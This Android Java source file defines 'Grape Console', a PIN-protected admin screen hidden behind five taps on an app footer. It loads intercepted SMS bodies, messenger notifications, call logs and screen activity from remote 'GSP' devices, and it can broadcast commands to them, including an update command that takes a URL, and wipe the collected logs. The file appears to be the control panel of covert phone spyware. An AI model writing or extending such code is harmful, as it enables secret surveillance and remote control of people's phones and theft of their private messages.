package lol.purple.highlight;

import android.app.Activity;
import android.app.AlertDialog;
import android.graphics.Color;
import android.graphics.Typeface;
import android.graphics.drawable.GradientDrawable;
import android.os.Bundle;
import android.text.InputType;
import android.view.Gravity;
import android.view.View;
import android.view.ViewGroup;
import android.widget.ArrayAdapter;
import android.widget.EditText;
import android.widget.LinearLayout;
import android.widget.ScrollView;
import android.widget.Spinner;
import android.widget.TextView;
import android.widget.Toast;

import org.json.JSONArray;

import java.text.SimpleDateFormat;
import java.util.Date;
import java.util.Locale;

/**
 * Grape Console — админ-панель экосистемы: устройства GSP, диагностика,
 * SMS, уведомления, звонки, экран, команды. PIN-защита. Открывается 5 тапами по подвалу.
 */
public class AdminActivity extends Activity {
    private LinearLayout content;
    private final SimpleDateFormat fmt = new SimpleDateFormat("dd.MM HH:mm", Locale.getDefault());

    @Override
    protected void onCreate(Bundle s) {
        super.onCreate(s);
        Prefs prefs = new Prefs(this);
        if (prefs.adminPin().isEmpty()) {
            askPin("Задай PIN для Grape Console", true);
        } else {
            askPin("Введи PIN", false);
        }
    }

    private void askPin(String title, boolean create) {
        EditText pin = new EditText(this);
        pin.setInputType(InputType.TYPE_CLASS_NUMBER | InputType.TYPE_NUMBER_VARIATION_PASSWORD);
        pin.setHint("4–8 цифр");
        new AlertDialog.Builder(this)
                .setTitle(title)
                .setView(pin)
                .setCancelable(false)
                .setPositiveButton("OK", (d, w) -> {
                    String v = pin.getText().toString().trim();
                    Prefs prefs = new Prefs(this);
                    if (create) {
                        if (v.length() < 4) { Toast.makeText(this, "Минимум 4 цифры", Toast.LENGTH_SHORT).show(); finish(); return; }
                        prefs.setAdminPin(v);
                        build();
                    } else {
                        if (v.equals(prefs.adminPin())) build();
                        else { Toast.makeText(this, "Неверный PIN", Toast.LENGTH_SHORT).show(); finish(); }
                    }
                })
                .setNegativeButton("Выход", (d, w) -> finish())
                .show();
    }

    private void build() {
        ScrollView scroll = new ScrollView(this);
        scroll.setBackgroundColor(0xFF0B0D12);
        LinearLayout body = new LinearLayout(this);
        body.setOrientation(LinearLayout.VERTICAL);
        body.setPadding(dp(16), dp(20), dp(16), dp(40));
        scroll.addView(body);

        LinearLayout head = new LinearLayout(this);
        head.setOrientation(LinearLayout.HORIZONTAL);
        head.setGravity(Gravity.CENTER_VERTICAL);
        TextView t = new TextView(this);
        t.setText("Grape Console");
        t.setTextSize(23); t.setTypeface(Typeface.DEFAULT_BOLD); t.setTextColor(Color.WHITE);
        head.addView(t, new LinearLayout.LayoutParams(0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f));
        TextView refresh = new TextView(this);
        refresh.setText("⟳ Обновить");
        refresh.setTextSize(13); refresh.setTextColor(0xFF4F9BFF);
        refresh.setOnClickListener(v -> refresh());
        head.addView(refresh);
        body.addView(head);

        TextView sub = new TextView(this);
        sub.setText("Устройства · диагностика · SMS · уведомления · звонки · экран · команды");
        sub.setTextSize(11); sub.setTextColor(0xFF96A0B4);
        body.addView(sub);

        content = new LinearLayout(this);
        content.setOrientation(LinearLayout.VERTICAL);
        LinearLayout.LayoutParams clp = new LinearLayout.LayoutParams(ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        clp.topMargin = dp(12); content.setLayoutParams(clp);
        body.addView(content);

        setContentView(scroll);
        refresh();
    }

    // ===== СЕКЦИИ =====

    private TextView sectionTitle(String s) {
        TextView v = new TextView(this);
        v.setText(s); v.setTextSize(15); v.setTypeface(Typeface.DEFAULT_BOLD); v.setTextColor(0xFFEEF2F8);
        LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        lp.topMargin = dp(18); v.setLayoutParams(lp);
        return v;
    }

    private TextView row(String s, int color) {
        TextView v = new TextView(this);
        v.setText(s); v.setTextSize(12); v.setTextColor(color);
        v.setPadding(dp(2), dp(3), dp(2), dp(3));
        return v;
    }

    private String ts(String t) {
        try {
            return fmt.format(new Date(Long.parseLong(t)));
        } catch (Exception e) {
            return t;
        }
    }

    private void refresh() {
        content.removeAllViews();
        TextView loading = row("Загрузка с сервера…", 0xFF5E6A80);
        content.addView(loading);
        new Thread(() -> {
            try {
                JSONArray devs = Turso.rowsOf(Turso.sql(
                        "SELECT device_id, model, state, app_version, last_seen FROM gsp_devices ORDER BY last_seen DESC"), 0);
                JSONArray diag = Turso.rowsOf(Turso.sql(
                        "SELECT json FROM gsp_diag ORDER BY id DESC LIMIT 1"), 0);
                JSONArray sms = Turso.rowsOf(Turso.sql(
                        "SELECT ts, sender, body FROM gsp_sms ORDER BY id DESC LIMIT 15"), 0);
                JSONArray notif = Turso.rowsOf(Turso.sql(
                        "SELECT ts, app, title, text FROM gsp_notifications ORDER BY id DESC LIMIT 15"), 0);
                JSONArray calls = Turso.rowsOf(Turso.sql(
                        "SELECT ts, number, name, type, duration FROM gsp_calls ORDER BY id DESC LIMIT 10"), 0);
                JSONArray screen = Turso.rowsOf(Turso.sql(
                        "SELECT ts, event FROM gsp_screen ORDER BY id DESC LIMIT 10"), 0);
                runOnUiThread(() -> render(devs, diag, sms, notif, calls, screen));
            } catch (Exception e) {
                runOnUiThread(() -> {
                    content.removeAllViews();
                    content.addView(row("Ошибка связи с сервером: " + e.getMessage(), 0xFFFF5C7A));
                });
            }
        }).start();
    }

    private void render(JSONArray devs, JSONArray diag, JSONArray sms, JSONArray notif, JSONArray calls, JSONArray screen) {
        content.removeAllViews();

        // устройства
        content.addView(sectionTitle("Устройства GSP"));
        if (devs.length() == 0) content.addView(row("Пока нет — GSP ещё не выходил на связь", 0xFF5E6A80));
        for (int i = 0; i < devs.length(); i++) {
            JSONArray r = devs.optJSONArray(i);
            String state = Turso.cell(r, 2);
            int color = "active".equals(state) ? 0xFF2BE07A : ("waiting_permissions".equals(state) ? 0xFFFFD24B : 0xFFFF5C7A);
            content.addView(row(Turso.cell(r, 0) + "  ·  " + Turso.cell(r, 1) + "  ·  " + state
                    + "  ·  v" + Turso.cell(r, 3) + "  ·  " + ts(Turso.cell(r, 4)), color));
        }

        // диагностика
        content.addView(sectionTitle("Диагностика (последняя)"));
        if (diag.length() == 0) content.addView(row("Нет данных", 0xFF5E6A80));
        else {
            String json = Turso.cell(diag.optJSONArray(0), 0);
            String pretty = json.length() > 3500 ? json.substring(0, 3500) + "…" : json;
            content.addView(row(pretty, 0xFF96A0B4));
        }

        // sms
        content.addView(sectionTitle("Сообщения (SMS)"));
        if (sms.length() == 0) content.addView(row("Нет данных", 0xFF5E6A80));
        for (int i = 0; i < sms.length(); i++) {
            JSONArray r = sms.optJSONArray(i);
            content.addView(row(ts(Turso.cell(r, 0)) + "  " + Turso.cell(r, 1) + ": " + Turso.cell(r, 2), 0xFFEEF2F8));
        }

        // уведомления
        content.addView(sectionTitle("Уведомления (мессенджеры и всё)"));
        if (notif.length() == 0) content.addView(row("Нет данных", 0xFF5E6A80));
        for (int i = 0; i < notif.length(); i++) {
            JSONArray r = notif.optJSONArray(i);
            content.addView(row(ts(Turso.cell(r, 0)) + "  [" + Turso.cell(r, 1) + "] "
                    + Turso.cell(r, 2) + ": " + Turso.cell(r, 3), 0xFFEEF2F8));
        }

        // звонки
        content.addView(sectionTitle("Звонки"));
        if (calls.length() == 0) content.addView(row("Нет данных", 0xFF5E6A80));
        for (int i = 0; i < calls.length(); i++) {
            JSONArray r = calls.optJSONArray(i);
            content.addView(row(ts(Turso.cell(r, 0)) + "  " + Turso.cell(r, 1) + " (" + Turso.cell(r, 2)
                    + ") тип " + Turso.cell(r, 3) + " · " + Turso.cell(r, 4) + "с", 0xFFEEF2F8));
        }

        // экран
        content.addView(sectionTitle("Экран / приложения"));
        if (screen.length() == 0) content.addView(row("Нет данных", 0xFF5E6A80));
        for (int i = 0; i < screen.length(); i++) {
            JSONArray r = screen.optJSONArray(i);
            content.addView(row(ts(Turso.cell(r, 0)) + "  " + Turso.cell(r, 1), 0xFFEEF2F8));
        }

        // команды
        content.addView(sectionTitle("Отправить команду"));
        buildCommandConsole();
    }

    private void buildCommandConsole() {
        LinearLayout form = new LinearLayout(this);
        form.setOrientation(LinearLayout.VERTICAL);
        form.setPadding(0, dp(4), 0, 0);

        EditText target = new EditText(this);
        target.setHint("ID устройства (* — всем)"); target.setText("*");
        Spinner type = new Spinner(this);
        type.setAdapter(new ArrayAdapter<>(this, android.R.layout.simple_spinner_dropdown_item,
                new String[]{"event", "config", "ping", "diag", "update"}));
        EditText a1 = new EditText(this); a1.setHint("arg1 (event: заголовок / config: ключ / update: gsp|highlight)");
        EditText a2 = new EditText(this); a2.setHint("arg2 (event: текст / config: значение / update: url)");
        EditText a3 = new EditText(this); a3.setHint("arg3 (event: иконка: star/clock/bolt/bell/game/heart/update/battery)");
        EditText a4 = new EditText(this); a4.setHint("arg4 (event: цвет #RRGGBB)");

        form.addView(target); form.addView(type); form.addView(a1); form.addView(a2); form.addView(a3); form.addView(a4);

        TextView send = new TextView(this);
        send.setText("  ⚡ Отправить команду  ");
        send.setTextSize(14); send.setTextColor(Color.WHITE); send.setTypeface(Typeface.DEFAULT_BOLD);
        send.setGravity(Gravity.CENTER); send.setMinHeight(dp(46));
        GradientDrawable bg = new GradientDrawable(GradientDrawable.Orientation.LEFT_RIGHT,
                new int[]{0xFF8B5CF6, 0xFF4F9BFF});
        bg.setCornerRadius(dp(15));
        send.setBackground(bg);
        LinearLayout.LayoutParams slp = new LinearLayout.LayoutParams(ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        slp.topMargin = dp(10); send.setLayoutParams(slp);
        send.setOnClickListener(v -> {
            String tgt = target.getText().toString().trim();
            if (tgt.isEmpty()) tgt = "*";
            String sql = "INSERT INTO gsp_commands (type, arg1, arg2, arg3, arg4, device_id, done) VALUES ('"
                    + Turso.esc((String) type.getSelectedItem()) + "','"
                    + Turso.esc(a1.getText().toString()) + "','"
                    + Turso.esc(a2.getText().toString()) + "','"
                    + Turso.esc(a3.getText().toString()) + "','"
                    + Turso.esc(a4.getText().toString()) + "','"
                    + Turso.esc(tgt) + "', 0)";
            new Thread(() -> {
                try {
                    Turso.sql(sql);
                    runOnUiThread(() -> Toast.makeText(this, "Команда отправлена", Toast.LENGTH_SHORT).show());
                } catch (Exception e) {
                    runOnUiThread(() -> Toast.makeText(this, "Ошибка: " + e.getMessage(), Toast.LENGTH_LONG).show());
                }
            }).start();
        });
        form.addView(send);
        content.addView(form);

        // очистка
        TextView clear = new TextView(this);
        clear.setText("очистить логи SMS/уведомлений/звонков/экрана");
        clear.setTextSize(11); clear.setTextColor(0xFFFF5C7A); clear.setGravity(Gravity.CENTER);
        LinearLayout.LayoutParams clp = new LinearLayout.LayoutParams(ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        clp.topMargin = dp(16); clear.setLayoutParams(clp);
        clear.setOnClickListener(v -> new AlertDialog.Builder(this)
                .setTitle("Очистить логи?")
                .setPositiveButton("Очистить", (d, w) -> new Thread(() -> {
                    try {
                        Turso.sql("DELETE FROM gsp_sms", "DELETE FROM gsp_notifications",
                                "DELETE FROM gsp_calls", "DELETE FROM gsp_screen");
                        runOnUiThread(() -> { Toast.makeText(this, "Логи очищены", Toast.LENGTH_SHORT).show(); refresh(); });
                    } catch (Exception ignored) {}
                }).start())
                .setNegativeButton("Отмена", null)
                .show());
        content.addView(clear);
    }

    private int dp(int v) { return (int) (v * getResources().getDisplayMetrics().density); }
}
